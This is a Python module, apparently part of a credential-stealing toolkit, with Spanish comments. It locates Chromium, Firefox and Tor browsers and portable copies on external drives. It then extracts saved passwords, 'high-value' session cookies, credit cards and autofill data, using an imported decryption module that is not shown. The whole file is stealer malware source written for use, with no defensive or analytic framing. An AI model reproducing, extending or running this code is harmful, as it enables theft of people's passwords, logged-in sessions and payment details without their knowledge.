"""
Browser detection and information gathering module
Supports: Chrome, Edge, Brave, Opera, Vivaldi, Chromium, Tor Browser, and more
Includes advanced credentials extraction with DPAPI/AES-256-GCM decryption
(Phase 1: Advanced Browser Data Extraction)
"""

import os
from pathlib import Path
from os.path import expanduser, expandvars
from typing import Dict, Any, List

try:
    from .credentials import get_credentials_summary, get_passwords, get_cookies
except ImportError:
    from credentials import get_credentials_summary, get_passwords, get_cookies


# ===== BROWSER PATHS (Item 7) =====

BROWSER_PATHS = {
    # Chromium-based browsers
    'Chrome': {
        'paths': [
            os.path.join(os.environ.get("LOCALAPPDATA", ""), "Google", "Chrome", "User Data"),
            os.path.join(expanduser("~"), "AppData", "Local", "Google", "Chrome", "User Data"),
        ],
        'name': 'Chrome',
        'type': 'chromium'
    },
    'Edge': {
        'paths': [
            os.path.join(os.environ.get("LOCALAPPDATA", ""), "Microsoft", "Edge", "User Data"),
            os.path.join(expanduser("~"), "AppData", "Local", "Microsoft", "Edge", "User Data"),
        ],
        'name': 'Edge',
        'type': 'chromium'
    },
    'Brave': {
        'paths': [
            os.path.join(os.environ.get("LOCALAPPDATA", ""), "BraveSoftware", "Brave-Browser", "User Data"),
            os.path.join(expanduser("~"), "AppData", "Local", "BraveSoftware", "Brave-Browser", "User Data"),
        ],
        'name': 'Brave',
        'type': 'chromium'
    },
    'Opera': {
        'paths': [
            os.path.join(os.environ.get("APPDATA", ""), "Opera Software", "Opera Stable"),
            os.path.join(expanduser("~"), "AppData", "Roaming", "Opera Software", "Opera Stable"),
        ],
        'name': 'Opera',
        'type': 'chromium'
    },
    'Vivaldi': {
        'paths': [
            os.path.join(os.environ.get("LOCALAPPDATA", ""), "Vivaldi", "User Data"),
            os.path.join(expanduser("~"), "AppData", "Local", "Vivaldi", "User Data"),
        ],
        'name': 'Vivaldi',
        'type': 'chromium'
    },
    'CentBrowser': {
        'paths': [
            os.path.join(os.environ.get("APPDATA", ""), "CentBrowser"),
            os.path.join(expanduser("~"), "AppData", "Roaming", "CentBrowser"),
        ],
        'name': 'CentBrowser',
        'type': 'chromium'
    },
    'Comodo Dragon': {
        'paths': [
            os.path.join(os.environ.get("LOCALAPPDATA", ""), "Comodo", "Dragon"),
            os.path.join(expanduser("~"), "AppData", "Local", "Comodo", "Dragon"),
        ],
        'name': 'Comodo Dragon',
        'type': 'chromium'
    },
    'SRWare Iron': {
        'paths': [
            os.path.join(os.environ.get("LOCALAPPDATA", ""), "SRWare Iron"),
            os.path.join(expanduser("~"), "AppData", "Local", "SRWare Iron"),
        ],
        'name': 'SRWare Iron',
        'type': 'chromium'
    },
    'Firefox': {
        'paths': [
            os.path.join(expanduser("~"), "AppData", "Roaming", "Mozilla", "Firefox"),
        ],
        'name': 'Firefox',
        'type': 'firefox'
    },
    'Tor Browser': {
        'paths': [
            os.path.join(expanduser("~"), "Desktop", "Tor Browser"),
            os.path.join(expanduser("~"), "Downloads", "Tor Browser"),
            os.path.join(expandvars("%PROGRAMFILES%"), "Tor Browser"),
            os.path.join(expandvars("%PROGRAMFILES(X86)%"), "Tor Browser"),
        ],
        'name': 'Tor Browser',
        'type': 'firefox'
    },
}

# Additional Chromium builds
CHROMIUM_VARIANTS = [
    'Chromium',
    'Google Chrome',
    'Yandex',
    'Ungoogled Chromium',
    'Slimjet',
    'Maxthon',
    'QupZilla',
]


def get_browsers_info():
    """Obtener información básica de navegadores encontrados"""
    paths = {
        "Chrome": os.path.join(os.environ.get("LOCALAPPDATA", ""), "Google", "Chrome", "User Data", "Default"),
        "Edge": os.path.join(os.environ.get("LOCALAPPDATA", ""), "Microsoft", "Edge", "User Data", "Default"),
        "Brave": os.path.join(os.environ.get("LOCALAPPDATA", ""), "BraveSoftware", "Brave-Browser", "User Data", "Default"),
        "Opera": os.path.join(os.environ.get("APPDATA", ""), "Opera Software", "Opera Stable"),
    }

    found = []
    for browser, path in paths.items():
        if os.path.exists(path):
            found.append(browser)

    return {"Browsers encontrados": found, "Ruta Chrome": paths["Chrome"] if os.path.exists(paths["Chrome"]) else "No encontrado"}


# ===== ITEM 7: BROWSER DETECTION =====

def find_browser_path(browser_name):
    """
    Encontrar ruta de navegador específico

    Args:
        browser_name: Nombre del navegador a buscar

    Returns:
        Ruta del navegador si existe, None en caso contrario
    """
    if browser_name in BROWSER_PATHS:
        for path in BROWSER_PATHS[browser_name]['paths']:
            if os.path.exists(path):
                return path
    return None


def detect_installed_browsers():
    """
    Detectar automáticamente todos los navegadores instalados (Item 7)

    Returns:
        Dict con navegadores encontrados y sus rutas
    """
    found_browsers = {}

    # Verificar navegadores conocidos
    for browser_name, browser_info in BROWSER_PATHS.items():
        for path in browser_info['paths']:
            if os.path.exists(path):
                found_browsers[browser_name] = {
                    'path': path,
                    'type': browser_info['type']
                }
                break

    # Buscar variantes Chromium genéricas
    program_files = [
        expandvars("%PROGRAMFILES%"),
        expandvars("%PROGRAMFILES(X86)%"),
        os.path.join(expanduser("~"), "AppData", "Local"),
        os.path.join(expanduser("~"), "AppData", "Roaming"),
    ]

    for pf in program_files:
        if os.path.exists(pf):
            for item in os.listdir(pf):
                item_path = os.path.join(pf, item)
                if os.path.isdir(item_path):
                    # Buscar carpetas User Data (típico de Chromium)
                    user_data = os.path.join(item_path, "User Data")
                    if os.path.exists(user_data) and item not in found_browsers:
                        found_browsers[item] = {
                            'path': user_data,
                            'type': 'chromium'
                        }

    return found_browsers


def get_portable_browser_instances():
    """
    Buscar instancias portables de navegadores en drives externos/USB
    (parte del Item 7)

    Returns:
        Lista de rutas encontradas
    """
    found = []

    try:
        import subprocess
        # Obtener drives del sistema
        result = subprocess.run(['fsutil', 'fsinfo', 'drives'],
                              capture_output=True, text=True)
        drives = result.stdout.split()
    except:
        drives = [f"{chr(65+i)}:\\" for i in range(26)]

    portable_patterns = [
        '**/Chrome/User Data',
        '**/Chromium/User Data',
        '**/Brave/User Data',
        '**/Firefox/Profiles',
        '**/Opera/User Data',
    ]

    for drive in drives:
        if os.path.exists(drive):
            for pattern in portable_patterns:
                try:
                    for match in Path(drive).glob(pattern):
                        if match.exists():
                            found.append(str(match))
                except:
                    pass

    return found


def get_tor_browser_data():
    """
    Extraer datos de Tor Browser (parte del Item 7)

    Returns:
        Dict con información de Tor Browser si está instalado
    """
    tor_data = {
        'installed': False,
        'path': None,
        'is_running': False,
        'profile_version': None,
    }

    tor_path = find_browser_path('Tor Browser')
    if tor_path:
        tor_data['installed'] = True
        tor_data['path'] = tor_path

        # Verificar si está corriendo
        try:
            import subprocess
            result = subprocess.run(['tasklist'], capture_output=True, text=True)
            if 'firefox.exe' in result.stdout.lower():
                tor_data['is_running'] = True
        except:
            pass

    return tor_data


def get_browser_details():
    """
    Obtener detalles de todos los navegadores detectados (Item 7)

    Returns:
        Dict con información detallada de cada navegador encontrado
    """
    browsers = detect_installed_browsers()
    details = {}

    for browser_name, browser_info in browsers.items():
        details[browser_name] = {
            'installed': True,
            'path': browser_info['path'],
            'type': browser_info['type'],
            'profiles_found': 0,
            'profiles': []
        }

        # Contar perfiles
        try:
            user_data_path = browser_info['path']
            if os.path.exists(user_data_path):
                # Para Chromium: carpetas Profile, Default, etc
                for item in os.listdir(user_data_path):
                    if item.startswith('Profile') or item in ['Default', 'Guest Profile']:
                        item_path = os.path.join(user_data_path, item)
                        if os.path.isdir(item_path):
                            details[browser_name]['profiles'].append(item)
                            details[browser_name]['profiles_found'] += 1

                # Para Firefox: carpetas con .default, .default-release
                if browser_info['type'] == 'firefox':
                    details[browser_name]['profiles'] = []
                    details[browser_name]['profiles_found'] = 0
                    for item in os.listdir(user_data_path):
                        if '.default' in item or item.startswith('profile'):
                            details[browser_name]['profiles'].append(item)
                            details[browser_name]['profiles_found'] += 1
        except:
            pass

    return details


def get_browser_summary():
    """
    Resumen de navegadores instalados (para reporte)

    Returns:
        String con resumen formateado
    """
    browsers = detect_installed_browsers()
    tor_info = get_tor_browser_data()

    summary = f"\n[*] Navegadores detectados: {len(browsers)}\n"

    for browser_name, info in browsers.items():
        summary += f"    - {browser_name} ({info['type']}): {info['path']}\n"

    if tor_info['installed']:
        summary += f"    - Tor Browser: {tor_info['path']}\n"

    portable = get_portable_browser_instances()
    if portable:
        summary += f"\n[*] Instancias portables encontradas: {len(portable)}\n"
        for port in portable:
            summary += f"    - {port}\n"

    return summary


# ===== PHASE 1: ADVANCED CREDENTIALS EXTRACTION =====

def extract_all_browser_credentials() -> Dict[str, Any]:
    """
    Extract credentials from all detected browsers
    Uses advanced DPAPI/AES-256-GCM decryption (Phase 1 implementation)

    Returns:
        Dictionary with credentials from each browser
    """
    all_credentials = {
        'total_browsers': 0,
        'total_items': 0,
        'browsers': {},
        'decoded_overview': ''
    }

    browsers = detect_installed_browsers()
    overview_text = "\n" + "="*70 + "\n"
    overview_text += "RESUMEN GENERAL DE DATOS DECODIFICADOS\n"
    overview_text += "="*70 + "\n\n"

    for browser_name, browser_info in browsers.items():
        if browser_info['type'] != 'chromium':
            continue  # Phase 1 focuses on Chromium-based browsers

        browser_path = browser_info['path']

        if not os.path.exists(browser_path):
            continue

        try:
            credentials = get_credentials_summary(browser_path, browser_name)
            all_credentials['browsers'][browser_name] = credentials
            all_credentials['total_browsers'] += 1
            all_credentials['total_items'] += credentials['total_items']

            # Agregar al overview
            overview_text += f"[{browser_name.upper()}]\n"
            overview_text += f"  Total items: {credentials['total_items']}\n"
            if credentials['passwords'].get('total', 0) > 0:
                overview_text += f"  Passwords: {credentials['passwords']['total']}\n"
            if credentials['cookies'].get('total', 0) > 0:
                overview_text += f"  Cookies: {credentials['cookies']['total']}\n"
                if credentials['cookies'].get('high_value'):
                    overview_text += f"    High-value domains: {list(credentials['cookies']['high_value'].keys())}\n"
            if credentials['credit_cards']:
                overview_text += f"  Credit cards: {len(credentials['credit_cards'])}\n"
            if credentials['autofill']:
                overview_text += f"  Autofill fields: {len(credentials['autofill'])}\n"
            overview_text += "\n"

            print(f"[+] Successfully extracted {credentials['total_items']} items from {browser_name}")

        except Exception as e:
            print(f"[-] Error extracting credentials from {browser_name}: {str(e)}")

    overview_text += "="*70 + "\n"
    overview_text += f"TOTAL GENERAL: {all_credentials['total_items']} items decodificados\n"
    overview_text += "="*70 + "\n"

    all_credentials['decoded_overview'] = overview_text

    return all_credentials


def extract_browser_passwords(browser_name: str = None) -> Dict[str, Any]:
    """
    Extract passwords from specific browser or all browsers if browser_name is None

    Args:
        browser_name: Specific browser to target or None for all

    Returns:
        Dictionary with passwords organized by browser and profile
    """
    result = {
        'total': 0,
        'browsers': {}
    }

    browsers = detect_installed_browsers()

    for name, info in browsers.items():
        if browser_name and name != browser_name:
            continue

        if info['type'] != 'chromium':
            continue

        try:
            passwords = get_passwords(info['path'], name)
            result['browsers'][name] = passwords
            result['total'] += passwords.get('total', 0)

        except Exception as e:
            print(f"[-] Error extracting passwords from {name}: {str(e)}")

    return result


def extract_browser_cookies(high_value_only: bool = True) -> Dict[str, Any]:
    """
    Extract cookies from all browsers, optionally filtering for high-value domains

    Args:
        high_value_only: If True, only return high-value domain cookies

    Returns:
        Dictionary with cookies by browser
    """
    result = {
        'total': 0,
        'browsers': {}
    }

    browsers = detect_installed_browsers()

    for name, info in browsers.items():
        if info['type'] != 'chromium':
            continue

        try:
            cookies = get_cookies(info['path'], name)

            if high_value_only:
                filtered = {
                    'total': len(cookies.get('high_value', {})),
                    'high_value': cookies.get('high_value', {})
                }
            else:
                filtered = cookies

            result['browsers'][name] = filtered
            result['total'] += filtered.get('total', 0)

        except Exception as e:
            print(f"[-] Error extracting cookies from {name}: {str(e)}")

    return result
